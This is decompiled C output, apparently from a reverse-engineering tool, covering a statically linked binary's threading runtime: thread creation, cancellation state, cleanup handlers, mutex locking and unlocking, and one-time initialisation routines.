undefined4 FUN_0040edd4(undefined8 param_1)

{
  undefined4 uVar1;
  undefined4 local_c;
  
  FUN_0040fff6(1,&local_c);
  uVar1 = FUN_00411748(param_1);
  FUN_0040fff6(local_c,0);
  return uVar1;
}



undefined4 FUN_0040ee37(undefined8 param_1)

{
  undefined4 uVar1;
  undefined4 local_c;
  
  FUN_0040fff6(1,&local_c);
  uVar1 = FUN_00414d58(param_1);
  FUN_0040fff6(local_c,0);
  return uVar1;
}



undefined8 FUN_0040ee6b(undefined4 param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 uVar1;
  undefined4 local_1c;
  
  FUN_0040fff6(1,&local_1c);
  uVar1 = FUN_004114a0(param_1,param_2,param_3);
  FUN_0040fff6(local_1c,0);
  return uVar1;
}



undefined4 FUN_0040f049(undefined8 param_1,undefined4 param_2,ulong param_3)

{
  undefined4 uVar1;
  undefined4 local_cc [5];
  ulong local_b8;
  
  local_b8 = param_3;
  FUN_0040fff6(1,local_cc);
  uVar1 = FUN_004111c8(param_1,param_2,local_b8 & 0xffffffff);
  FUN_0040fff6(local_cc[0],0);
  return uVar1;
}



undefined4 FUN_0040f0b6(undefined8 param_1,undefined8 param_2)

{
  undefined4 uVar1;
  undefined4 local_14;
  
  FUN_0040fff6(1,&local_14);
  uVar1 = FUN_004111a0(param_1,param_2);
  FUN_0040fff6(local_14,0);
  return uVar1;
}



undefined4 FUN_0040f1f8(undefined4 param_1,undefined4 param_2,undefined8 param_3)

{
  undefined4 uVar1;
  undefined4 local_cc [5];
  undefined8 local_b8;
  
  local_b8 = param_3;
  FUN_0040fff6(1,local_cc);
  uVar1 = FUN_00410e44(param_1,param_2,local_b8);
  FUN_0040fff6(local_cc[0],0);
  return uVar1;
}



undefined4 FUN_0040f266(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 local_c;
  
  FUN_0040fff6(1,&local_c);
  uVar1 = FUN_00410f28(param_1);
  FUN_0040fff6(local_c,0);
  return uVar1;
}



void FUN_0040f2e6(void)

{
  undefined8 *puVar1;
  
  for (puVar1 = &DAT_00520180;
      ((undefined1 *)puVar1[2] < &stack0x00000000 || (&stack0x00000000 < (undefined1 *)puVar1[3]));
      puVar1 = puVar1 + 4) {
  }
  return;
}



undefined ** FUN_0040f304(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



undefined8 FUN_0040f349(void)

{
  long lVar1;
  
  lVar1 = FUN_0040f304();
  return *(undefined8 *)(lVar1 + 0x20);
}



undefined8 FUN_0040f364(long param_1,long *param_2)

{
  int iVar1;
  undefined8 uVar2;
  undefined1 local_1f8 [208];
  undefined1 local_128 [128];
  undefined1 local_a8 [128];
  long local_28;
  long local_20;
  long local_18;
  long local_10;
  
  iVar1 = FUN_00410dc0(local_1f8,1);
  uVar2 = 1;
  if (iVar1 == 0) {
    *(undefined1 **)(param_1 + 0x40) = local_1f8;
    *(undefined4 *)(param_1 + 0x38) = 0;
    FUN_00413924(local_a8);
    FUN_004138dc(local_a8,DAT_0052876c);
    FUN_0041169c(1,local_a8,local_128);
    do {
      FUN_00411088(&local_18,0);
      local_28 = *param_2 - local_18;
      local_20 = param_2[1] + local_10 * -1000;
      if (local_20 < 0) {
        local_20 = local_20 + 1000000000;
        local_28 = local_28 + -1;
      }
      if (local_28 < 0) break;
      iVar1 = FUN_004111a0(&local_28);
    } while (iVar1 != 0);
    FUN_0041169c(2,local_128,0);
    uVar2 = 0;
  }
  *(undefined8 *)(param_1 + 0x40) = 0;
  return uVar2;
}



void FUN_0040f486(long param_1)

{
  FUN_004110b0(*(undefined4 *)(param_1 + 0x28),DAT_0052876c);
  return;
}



void FUN_0040f494(long param_1)

{
  undefined1 auStack_98 [136];
  
  FUN_0041169c(2,0,auStack_98);
  FUN_00413900(auStack_98,DAT_0052876c);
  *(undefined4 *)(param_1 + 0x38) = 0;
  do {
    FUN_004116f4(auStack_98);
  } while (*(int *)(param_1 + 0x38) != DAT_0052876c);
  return;
}



void thunk_FUN_0040f494(long param_1)

{
  undefined1 auStack_98 [136];
  
  FUN_0041169c(2,0,auStack_98);
  FUN_00413900(auStack_98,DAT_0052876c);
  *(undefined4 *)(param_1 + 0x38) = 0;
  do {
    FUN_004116f4(auStack_98);
  } while (*(int *)(param_1 + 0x38) != DAT_0052876c);
  return;
}



void FUN_0040f577(void)

{
  undefined *puVar1;
  undefined4 uVar2;
  
  puVar1 = (undefined *)FUN_0040f304();
  if (DAT_00528768 != -1) {
    FUN_00414693(DAT_0052d2e0);
    DAT_0052d2e8 = 0;
    DAT_0052d2e0 = 0;
    FUN_00410f28(DAT_00528768);
    FUN_00410f28(DAT_0053b9f8);
    DAT_0053b9f8 = 0xffffffff;
    DAT_00528768 = -1;
  }
  uVar2 = FUN_00411010();
  *(undefined4 *)(puVar1 + 0x28) = uVar2;
  PTR_LOOP_00528760 = puVar1;
  *(undefined **)puVar1 = puVar1;
  *(undefined **)(puVar1 + 8) = puVar1;
  *(undefined **)(puVar1 + 0x80) = &DAT_0052d36c;
  *(undefined **)(puVar1 + 0x90) = &DAT_0052d370;
  return;
}



void FUN_0040f673(void)

{
  int iVar1;
  undefined *puVar2;
  ulong uVar3;
  undefined1 *local_148;
  undefined1 local_140 [128];
  undefined4 local_c0;
  undefined1 local_a8 [128];
  ulong local_28 [3];
  
  if (DAT_0052d2d8 == 0) {
    DAT_0052d2d8 = (ulong)&stack0xffffffffffbffeb8 & 0xffffffffffe00000;
    DAT_00528188 = FUN_00411010();
    PTR_DAT_005281e0 = &DAT_0052d36c;
    PTR_DAT_005281f0 = &DAT_0052d370;
    DAT_005289c8 = 0;
    for (puVar2 = PTR_DAT_00528948; puVar2 != (undefined *)0x0;
        puVar2 = *(undefined **)(puVar2 + 0x38)) {
      if (*(int *)(puVar2 + 0x50) != 1) {
        *(undefined4 *)(puVar2 + 0x50) = 0;
      }
    }
    FUN_00411060(3,local_28);
    iVar1 = FUN_00410ffc();
    uVar3 = (ulong)(iVar1 * -2 + 0x200000);
    if (uVar3 < local_28[0]) {
      local_28[0] = uVar3;
      FUN_0041164c(3,local_28);
    }
    local_148 = &LAB_0040fb51;
    FUN_00413924(local_140);
    local_c0 = 0;
    FUN_00410c99(DAT_0052876c,&local_148,0);
    local_148 = &LAB_0040facf;
    FUN_004138dc(local_140,DAT_0052876c);
    FUN_00410c99(DAT_00528770,&local_148,0);
    if (0 < DAT_00528774) {
      local_148 = &DAT_0040f353;
      FUN_00413924(local_140);
      FUN_00410c99(DAT_00528774,&local_148,0);
    }
    FUN_00413924(local_a8);
    FUN_004138dc(local_a8,DAT_0052876c);
    FUN_0041169c(0,local_a8,0);
    FUN_00413900(local_a8,DAT_0052876c);
    FUN_004138dc(local_a8,DAT_00528770);
    FUN_0041169c(1,local_a8,0);
    FUN_00415098(&LAB_0040f4e6,0);
  }
  return;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

undefined4 FUN_0040f818(void)

{
  int iVar1;
  undefined8 uVar2;
  long lVar3;
  int *piVar4;
  undefined1 auStack_c8 [8];
  undefined4 local_c0;
  int local_18;
  undefined4 local_14;
  
  *DAT_0052d2f8 = 1;
  if (DAT_0052d2d8 == 0) {
    FUN_0040f673();
  }
  DAT_0052d2e0 = FUN_00413b00(DAT_0052f3c8 * 2 + -0x20);
  if (DAT_0052d2e0 == 0) {
    return 0xffffffff;
  }
  DAT_0052d2e8 = DAT_0052d2e0 + -0x20 + DAT_0052f3c8 * 2;
  iVar1 = FUN_004112b0(&local_18);
  if (iVar1 == -1) {
    FUN_00414693(DAT_0052d2e0);
    return 0xffffffff;
  }
  iVar1 = DAT_0053b9f4;
  if (DAT_0053b9f4 == 0) {
    iVar1 = DAT_00528404;
  }
  DAT_00528404 = iVar1;
  if ((iVar1 != 0) && ((char)((byte)DAT_00528408 | (byte)DAT_0053b9dc) < '\0')) {
    FUN_0040e875(PTR_DAT_00528490,0);
    iVar1 = FUN_00410df0(FUN_0040d732,DAT_0052d2e8,0xf00,(long)local_18);
    if (iVar1 != -1) {
      _DAT_00528718 = &DAT_00528460;
      _DAT_00528710 = 8;
      _DAT_0053b9e8 = &DAT_00528460;
      _DAT_00528480 = 0x801;
      DAT_00528488 = iVar1;
      FUN_0041067c();
    }
    FUN_0040e91f(PTR_DAT_00528490);
    if (iVar1 != 0) goto LAB_0040f965;
  }
  iVar1 = FUN_00410df0(FUN_0040d048,DAT_0052d2e8,0xf00,(long)local_18);
LAB_0040f965:
  if (iVar1 == -1) {
    FUN_00414693(DAT_0052d2e0);
    FUN_00410f28(local_18);
    FUN_00410f28(local_14);
    return 0xffffffff;
  }
  _DAT_00528480 = 0x801;
  DAT_00528768 = local_14;
  DAT_0053b9f8 = local_18;
  DAT_00528488 = iVar1;
  if ((DAT_0053b9f0 != 0) && (0 < DAT_00528774)) {
    FUN_0040e241();
    uVar2 = FUN_0040f304();
    FUN_0040f494(uVar2);
  }
  local_c0 = 5;
  do {
    lVar3 = FUN_00411790(DAT_00528768,auStack_c8,0xa8);
    if (lVar3 != -1) {
      return 0;
    }
    piVar4 = (int *)FUN_0040c803();
  } while (*piVar4 == 4);
  return 0;
}



undefined4
FUN_0040fa18(undefined8 *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  long lVar2;
  long lVar3;
  int *piVar4;
  long local_d8;
  undefined4 local_d0;
  undefined8 local_c8;
  undefined8 local_c0;
  undefined8 local_b8;
  undefined1 local_b0 [136];
  
  if ((DAT_00528768 < 0) && (iVar1 = FUN_0040f818(), iVar1 < 0)) {
    return 0xb;
  }
  lVar2 = FUN_0040f304();
  local_d0 = 0;
  local_d8 = lVar2;
  local_c8 = param_2;
  local_c0 = param_3;
  local_b8 = param_4;
  FUN_0041169c(2,0,local_b0);
  do {
    lVar3 = FUN_00411790(DAT_00528768,&local_d8,0xa8);
    if (lVar3 != -1) break;
    piVar4 = (int *)FUN_0040c803();
  } while (*piVar4 == 4);
  thunk_FUN_0040f494(lVar2);
  if (*(int *)(lVar2 + 0x60) == 0) {
    *param_1 = *(undefined8 *)(lVar2 + 0x58);
  }
  return *(undefined4 *)(lVar2 + 0x60);
}



undefined8 FUN_0040fb71(void)

{
  undefined8 uStack_8;
  
  DAT_0052d2f8 = FUN_0041551c(0);
  return uStack_8;
}



undefined8 FUN_0040fd67(undefined4 *param_1)

{
  int iVar1;
  
  iVar1 = FUN_00410ffc();
  *param_1 = 0;
  *(long *)(param_1 + 6) = (long)iVar1;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 1;
  param_1[4] = 0;
  *(undefined8 *)(param_1 + 10) = 0;
  param_1[8] = 0;
  *(long *)(param_1 + 0xc) = 0x200000 - (long)iVar1;
  return 0;
}



undefined1  [16] FUN_0040fdb7(long param_1,long param_2)

{
  int iVar1;
  undefined8 uVar2;
  ulong uVar3;
  undefined1 auVar4 [16];
  undefined8 uStack_18;
  
  iVar1 = FUN_00410ffc();
  uVar3 = (ulong)iVar1;
  uVar2 = 0x16;
  uVar3 = ((param_2 + -1 + uVar3) / uVar3) * uVar3;
  if (uVar3 < *(ulong *)(param_1 + 0x30)) {
    *(ulong *)(param_1 + 0x18) = uVar3;
    uVar2 = 0;
  }
  auVar4._8_8_ = uStack_18;
  auVar4._0_8_ = uVar2;
  return auVar4;
}



undefined8 FUN_0040fe10(long param_1,int *param_2)

{
  int iVar1;
  int iVar2;
  undefined8 uVar3;
  
  iVar1 = FUN_004114f0(*(undefined4 *)(param_1 + 4));
  iVar2 = FUN_0041151c(*(undefined4 *)(param_1 + 4));
  if ((*param_2 < iVar2) || (iVar1 < *param_2)) {
    uVar3 = 0x16;
  }
  else {
    FUN_00412e50(param_1 + 8,param_2,4);
    uVar3 = 0;
  }
  return uVar3;
}



undefined ** FUN_0040fe58(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



void FUN_0040fe9d(undefined8 *param_1)

{
  long lVar1;
  undefined8 *puVar2;
  
  lVar1 = FUN_0040fe58();
  for (puVar2 = *(undefined8 **)(lVar1 + 0x70); (puVar2 != (undefined8 *)0x0 && (param_1 < puVar2));
      puVar2 = (undefined8 *)puVar2[3]) {
    (*(code *)*puVar2)(puVar2[1]);
  }
  if (*(long *)(lVar1 + 600) != 0) {
    FUN_0041595b();
    return;
  }
  return;
}



void FUN_0040fede(undefined8 *param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 *puVar1;
  long lVar2;
  
  lVar2 = FUN_0040fe58();
  *param_1 = param_2;
  param_1[1] = param_3;
  *(int *)(param_1 + 2) = (int)*(char *)(lVar2 + 0x79);
  puVar1 = *(undefined8 **)(lVar2 + 0x70);
  param_1[3] = puVar1;
  if ((puVar1 != (undefined8 *)0x0) && (puVar1 <= param_1)) {
    param_1[3] = 0;
  }
  *(undefined1 *)(lVar2 + 0x79) = 0;
  *(undefined8 **)(lVar2 + 0x70) = param_1;
  return;
}



void FUN_0040ff29(undefined8 *param_1,int param_2)

{
  long lVar1;
  
  if (param_2 != 0) {
    (*(code *)*param_1)(param_1[1]);
  }
  lVar1 = FUN_0040fe58();
  *(undefined8 *)(lVar1 + 0x70) = param_1[3];
  return;
}



void FUN_0040ff46(undefined8 *param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 *puVar1;
  long lVar2;
  
  lVar2 = FUN_0040fe58();
  *param_1 = param_2;
  param_1[1] = param_3;
  puVar1 = *(undefined8 **)(lVar2 + 0x70);
  param_1[3] = puVar1;
  if ((puVar1 != (undefined8 *)0x0) && (puVar1 <= param_1)) {
    param_1[3] = 0;
  }
  *(undefined8 **)(lVar2 + 0x70) = param_1;
  return;
}



void FUN_0040ff83(undefined8 *param_1,int param_2)

{
  long lVar1;
  
  lVar1 = FUN_0040fe58();
  if (param_2 != 0) {
    (*(code *)*param_1)(param_1[1]);
  }
  *(undefined8 *)(lVar1 + 0x70) = param_1[3];
  *(char *)(lVar1 + 0x79) = (char)*(undefined4 *)(param_1 + 2);
  if ((*(char *)(lVar1 + 0x7a) != '\0') && (*(short *)(lVar1 + 0x78) == 0x100)) {
    FUN_0040c8eb(0xffffffffffffffff,&stack0xffffffffffffffe8);
  }
  return;
}



undefined8 FUN_0040ffd3(void)

{
  long lVar1;
  undefined8 uStack_8;
  
  lVar1 = FUN_0040fe58();
  if ((*(char *)(lVar1 + 0x7a) != '\0') && (*(char *)(lVar1 + 0x78) == '\0')) {
    FUN_0040c8eb(0xffffffffffffffff,&uStack_8);
  }
  return uStack_8;
}



undefined1  [16] FUN_0040fff6(uint param_1,int *param_2)

{
  undefined8 uVar1;
  long lVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_18;
  
  uVar1 = 0x16;
  if (param_1 < 2) {
    lVar2 = FUN_0040fe58();
    if (param_2 != (int *)0x0) {
      *param_2 = (int)*(char *)(lVar2 + 0x79);
    }
    *(char *)(lVar2 + 0x79) = (char)param_1;
    if ((*(char *)(lVar2 + 0x7a) != '\0') && (*(short *)(lVar2 + 0x78) == 0x100)) {
      FUN_0040c8eb(0xffffffffffffffff,&uStack_18);
    }
    uVar1 = 0;
  }
  auVar3._8_8_ = uStack_18;
  auVar3._0_8_ = uVar1;
  return auVar3;
}



void FUN_0041014c(long *param_1,long param_2)

{
  long lVar1;
  
  do {
    lVar1 = *param_1;
    if (lVar1 == 0) {
LAB_00410168:
      *param_1 = param_2;
      return;
    }
    if (*(int *)(lVar1 + 0x2c) < *(int *)(param_2 + 0x2c)) {
      *(long *)(param_2 + 0x10) = lVar1;
      goto LAB_00410168;
    }
    param_1 = (long *)(lVar1 + 0x10);
  } while( true );
}



undefined8 thunk_FUN_0041018c(long *param_1,long param_2)

{
  long lVar1;
  
  while( true ) {
    lVar1 = *param_1;
    if (lVar1 == 0) {
      return 0;
    }
    if (lVar1 == param_2) break;
    param_1 = (long *)(lVar1 + 0x10);
  }
  *param_1 = *(long *)(lVar1 + 0x10);
  *(undefined8 *)(lVar1 + 0x10) = 0;
  return 1;
}



undefined8 FUN_0041018c(long *param_1,long param_2)

{
  long lVar1;
  
  while( true ) {
    lVar1 = *param_1;
    if (lVar1 == 0) {
      return 0;
    }
    if (lVar1 == param_2) break;
    param_1 = (long *)(lVar1 + 0x10);
  }
  *param_1 = *(long *)(lVar1 + 0x10);
  *(undefined8 *)(lVar1 + 0x10) = 0;
  return 1;
}



undefined8 FUN_00410197(undefined8 *param_1)

{
  *param_1 = 0;
  *(undefined4 *)(param_1 + 1) = 0;
  param_1[2] = 0;
  return 0;
}



undefined8 FUN_004101de(long param_1,long param_2)

{
  undefined8 uVar1;
  undefined8 uStack_18;
  
  if (param_2 == 0) {
    FUN_0040e875(*(undefined8 *)(param_1 + 0x30),param_1);
  }
  else if (*(char *)(param_1 + 0x78) != '\0') {
    return uStack_18;
  }
  *(long *)(param_1 + 0x2d8) = param_2;
  if (param_2 != 0) {
    return uStack_18;
  }
  uVar1 = FUN_0040e91f(*(undefined8 *)(param_1 + 0x30));
  return uVar1;
}



void thunk_FUN_0040f486(long param_1)

{
  FUN_004110b0(*(undefined4 *)(param_1 + 0x28),DAT_0052876c);
  return;
}



undefined8 FUN_00410224(long param_1)

{
  long lVar1;
  long lVar2;
  
  FUN_0040e875(param_1,0);
  lVar2 = *(long *)(param_1 + 0x10);
  *(undefined8 *)(param_1 + 0x10) = 0;
  FUN_0040e91f(param_1);
  while (lVar2 != 0) {
    lVar1 = *(long *)(lVar2 + 0x10);
    *(undefined1 *)(lVar2 + 0x2d1) = 1;
    *(undefined8 *)(lVar2 + 0x10) = 0;
    thunk_FUN_0040f486(lVar2);
    lVar2 = lVar1;
  }
  return 0;
}



undefined ** FUN_00410273(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



void thunk_FUN_0040f494(long param_1)

{
  undefined1 auStack_98 [136];
  
  FUN_0041169c(2,0,auStack_98);
  FUN_00413900(auStack_98,DAT_0052876c);
  *(undefined4 *)(param_1 + 0x38) = 0;
  do {
    FUN_004116f4(auStack_98);
  } while (*(int *)(param_1 + 0x38) != DAT_0052876c);
  return;
}



undefined8 FUN_004104cc(ulong param_1,long param_2)

{
  bool bVar1;
  undefined8 uVar2;
  int iVar3;
  ulong local_38;
  undefined1 *local_30;
  long local_20;
  
  local_20 = FUN_00410273();
  if ((*(int *)(param_2 + 0x10) == 0 || *(int *)(param_2 + 0x10) == 3) ||
     (uVar2 = 0x16, *(long *)(param_2 + 8) == local_20)) {
    local_30 = &LAB_004102b8;
    *(undefined1 *)(local_20 + 0x2d1) = 0;
    local_38 = param_1;
    FUN_004101de(local_20,&local_38);
    FUN_0040e875(param_1,local_20);
    if ((*(char *)(local_20 + 0x7a) == '\0') || (bVar1 = true, *(char *)(local_20 + 0x78) != '\0'))
    {
      bVar1 = false;
      FUN_0041014c(param_1 + 0x10,local_20);
    }
    FUN_0040e91f(param_1);
    if (bVar1) {
      FUN_004101de(local_20,0);
    }
    else {
      param_1 = 0;
      FUN_0041082d(param_2);
      while( true ) {
        iVar3 = (int)param_1;
        thunk_FUN_0040f494(local_20);
        if ((*(char *)(local_20 + 0x2d1) != '\0') ||
           ((*(char *)(local_20 + 0x2d0) != '\0' && (*(char *)(local_20 + 0x78) == '\0')))) break;
        param_1 = (ulong)(iVar3 + 1);
      }
      FUN_004101de(local_20,0);
      if (*(char *)(local_20 + 0x2d0) == '\0') goto LAB_00410613;
      if (*(char *)(local_20 + 0x78) != '\0') goto LAB_00410613;
      *(undefined1 *)(local_20 + 0x2d0) = 0;
      FUN_00410a11(param_2);
    }
    FUN_0040c8eb(0xffffffffffffffff,&local_38);
    do {
      iVar3 = (int)param_1;
      thunk_FUN_0040f486(local_20);
LAB_00410613:
      param_1 = (ulong)(iVar3 - 1U);
    } while (iVar3 - 1U != 0xffffffff);
    FUN_00410a11(param_2);
    uVar2 = 0;
  }
  return uVar2;
}



void FUN_0041067c(void)

{
  return;
}



void FUN_0041067d(void)

{
  return;
}



void FUN_0041067e(void)

{
  return;
}



undefined1  [16] FUN_00410680(void)

{
  undefined *puVar1;
  undefined1 auStack_18 [16];
  
  FUN_0041076b(auStack_18);
  FUN_00410777(auStack_18,1);
  for (puVar1 = PTR_DAT_00528948; puVar1 != (undefined *)0x0;
      puVar1 = *(undefined **)(puVar1 + 0x38)) {
    FUN_0041070e(puVar1 + 0x58,auStack_18);
  }
  FUN_00410774(auStack_18);
  return auStack_18;
}



undefined8 FUN_004106c4(long *param_1)

{
  long lVar1;
  
  do {
    if (*param_1 != 0) {
      return 0x10;
    }
    LOCK();
    lVar1 = *param_1;
    if (lVar1 == 0) {
      *param_1 = 1;
    }
    UNLOCK();
  } while (lVar1 != 0);
  return 0;
}



undefined8 FUN_004106e9(long *param_1)

{
  long lVar1;
  
  do {
    if (*param_1 != 0) {
      return 0x10;
    }
    LOCK();
    lVar1 = *param_1;
    if (lVar1 == 0) {
      *param_1 = 1;
    }
    UNLOCK();
  } while (lVar1 != 0);
  return 0;
}



undefined8 FUN_0041070e(long param_1,undefined4 *param_2)

{
  undefined4 uVar1;
  
  *(undefined8 *)(param_1 + 0x18) = 0;
  *(undefined4 *)(param_1 + 0x20) = 0;
  uVar1 = 3;
  if (param_2 != (undefined4 *)0x0) {
    uVar1 = *param_2;
  }
  *(undefined4 *)(param_1 + 0x10) = uVar1;
  *(undefined4 *)(param_1 + 4) = 0;
  *(undefined8 *)(param_1 + 8) = 0;
  return 0;
}



undefined8 FUN_0041076b(undefined4 *param_1)

{
  *param_1 = 3;
  return 0;
}



undefined8 FUN_00410774(void)

{
  return 0;
}



undefined8 FUN_00410777(uint *param_1,uint param_2)

{
  undefined8 uVar1;
  
  uVar1 = 0x16;
  if (param_2 < 4) {
    *param_1 = param_2;
    uVar1 = 0;
  }
  return uVar1;
}



undefined8 FUN_004107a8(void)

{
  undefined8 uStack_8;
  
  FUN_0041070e(&DAT_0052d320,0);
  FUN_00410197(&DAT_0052d350,0);
  if (DAT_0052d368 < 0x7ffffffc) {
    DAT_0052d368 = DAT_0052d368 + 4;
  }
  else {
    DAT_0052d368 = 0;
  }
  return uStack_8;
}



undefined ** FUN_004107e8(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &PTR_LOOP_00528160;
  if ((&stack0x00000000 < DAT_0052d2d8) &&
     ((&stack0x00000000 < DAT_0052d2e0 ||
      (ppuVar1 = (undefined **)&DAT_00528460, DAT_0052d2e8 <= &stack0x00000000)))) {
    if (DAT_0053b9d8 != 0) {
      ppuVar1 = (undefined **)FUN_0040f2e6();
      return ppuVar1;
    }
    ppuVar1 = (undefined **)(((ulong)&stack0x00000000 | 0x1fffff) - 0x2ff);
  }
  return ppuVar1;
}



undefined8 FUN_0041082d(long param_1)

{
  int iVar1;
  long lVar2;
  
  iVar1 = *(int *)(param_1 + 0x10);
  if (iVar1 == 1) {
    lVar2 = FUN_004107e8();
    if (*(long *)(param_1 + 8) != lVar2) {
      return 1;
    }
    if (0 < *(int *)(param_1 + 4)) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      return 0;
    }
    *(undefined8 *)(param_1 + 8) = 0;
  }
  else {
    if (1 < iVar1) {
      if (iVar1 == 2) {
        lVar2 = FUN_004107e8();
        if (*(long *)(param_1 + 8) != lVar2) {
          return 1;
        }
        if (*(long *)(param_1 + 0x18) == 0) {
          return 1;
        }
        *(undefined8 *)(param_1 + 8) = 0;
      }
      else if (iVar1 != 3) {
        return 0x16;
      }
      FUN_0040e6ef(param_1 + 0x18);
      return 0;
    }
    if (iVar1 != 0) {
      return 0x16;
    }
  }
  FUN_0040e91f(param_1 + 0x18);
  return 0;
}



void FUN_004108ac(void)

{
  FUN_0041082d(&DAT_0052d320);
  return;
}



ulong FUN_004108b6(long param_1)

{
  int iVar1;
  uint uVar2;
  long lVar3;
  undefined8 uVar4;
  ulong uVar5;
  
  iVar1 = *(int *)(param_1 + 0x10);
  if (iVar1 == 1) {
    lVar3 = FUN_004107e8();
    if (*(long *)(param_1 + 8) == lVar3) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
      uVar5 = 0;
    }
    else {
      uVar2 = FUN_004106c4(param_1 + 0x18);
      uVar5 = (ulong)uVar2;
      if (uVar2 == 0) {
        *(long *)(param_1 + 8) = lVar3;
        *(undefined4 *)(param_1 + 4) = 0;
      }
    }
  }
  else {
    if (iVar1 < 2) {
      if (iVar1 == 0) {
        uVar5 = FUN_004106c4(param_1 + 0x18);
        return uVar5;
      }
    }
    else {
      if (iVar1 == 2) {
        uVar2 = FUN_004106e9(param_1 + 0x18);
        if (uVar2 != 0) {
          return (ulong)uVar2;
        }
        uVar4 = FUN_004107e8();
        *(undefined8 *)(param_1 + 8) = uVar4;
        return 0;
      }
      if (iVar1 == 3) {
        uVar5 = FUN_004106e9(param_1 + 0x18);
        return uVar5;
      }
    }
    uVar5 = 0x16;
  }
  return uVar5;
}



undefined8 FUN_0041094a(long param_1,long param_2)

{
  int iVar1;
  long lVar2;
  
  if (999999999 < *(ulong *)(param_2 + 8)) {
    return 0x16;
  }
  iVar1 = *(int *)(param_1 + 0x10);
  if (iVar1 == 1) {
    lVar2 = FUN_004107e8();
    if (*(long *)(param_1 + 8) == lVar2) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    }
    else {
      FUN_0040e875(param_1 + 0x18,lVar2);
      *(long *)(param_1 + 8) = lVar2;
      *(undefined4 *)(param_1 + 4) = 0;
    }
  }
  else if (iVar1 < 2) {
    if (iVar1 != 0) {
      return 0x16;
    }
    FUN_0040e875(param_1 + 0x18,0);
  }
  else {
    if (iVar1 != 2) {
      if (iVar1 != 3) {
        return 0x16;
      }
      iVar1 = FUN_0040e9d0(param_1 + 0x18,0,param_2);
      if (iVar1 != 0) {
        return 0;
      }
      return 0x6e;
    }
    lVar2 = FUN_004107e8();
    if (*(long *)(param_1 + 8) == lVar2) {
      return 0x23;
    }
    iVar1 = FUN_0040e9d0(param_1 + 0x18,lVar2,param_2);
    if (iVar1 == 0) {
      return 0x6e;
    }
    *(long *)(param_1 + 8) = lVar2;
  }
  return 0;
}



undefined1  [16] FUN_00410a11(long param_1)

{
  int iVar1;
  undefined8 uVar2;
  long lVar3;
  undefined1 auVar4 [16];
  undefined8 uStack_18;
  
  iVar1 = *(int *)(param_1 + 0x10);
  if (iVar1 == 1) {
    lVar3 = FUN_004107e8();
    if (*(long *)(param_1 + 8) == lVar3) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + 1;
    }
    else {
      FUN_0040e875(param_1 + 0x18,lVar3);
      *(long *)(param_1 + 8) = lVar3;
      *(undefined4 *)(param_1 + 4) = 0;
    }
  }
  else if (iVar1 < 2) {
    if (iVar1 != 0) {
LAB_00410a34:
      uVar2 = 0x16;
      goto LAB_00410aa6;
    }
    FUN_0040e875(param_1 + 0x18,0);
  }
  else if (iVar1 == 2) {
    lVar3 = FUN_004107e8();
    uVar2 = 0x23;
    if (*(long *)(param_1 + 8) == lVar3) goto LAB_00410aa6;
    FUN_0040e816(param_1 + 0x18,lVar3);
    *(long *)(param_1 + 8) = lVar3;
  }
  else {
    if (iVar1 != 3) goto LAB_00410a34;
    FUN_0040e816(param_1 + 0x18,0);
  }
  uVar2 = 0;
LAB_00410aa6:
  auVar4._8_8_ = uStack_18;
  auVar4._0_8_ = uVar2;
  return auVar4;
}



void FUN_00410aaa(void)

{
  FUN_00410a11(&DAT_0052d320);
  return;
}



undefined8 FUN_00410ab4(uint *param_1,code *param_2)

{
  uint uVar1;
  undefined1 auStack_38 [32];
  
  if (*param_1 != 2) {
    FUN_00410a11(&DAT_0052d320);
    if (((*param_1 & 3) == 1) && ((*param_1 & 0xfffffffc) != DAT_0052d368)) {
      *param_1 = 0;
    }
    while (uVar1 = *param_1, (uVar1 & 3) == 1) {
      FUN_004104cc(&DAT_0052d350,&DAT_0052d320);
    }
    if (uVar1 == 0) {
      *param_1 = DAT_0052d368 | 1;
      FUN_0041082d(&DAT_0052d320);
      FUN_0040ff46(auStack_38,FUN_00410b83,param_1);
      (*param_2)();
      FUN_0040ff29(auStack_38,0);
      FUN_00410a11(&DAT_0052d320);
      *param_1 = 2;
    }
    FUN_0041082d(&DAT_0052d320);
    if (uVar1 == 0) {
      FUN_00410224(&DAT_0052d350);
    }
  }
  return 0;
}



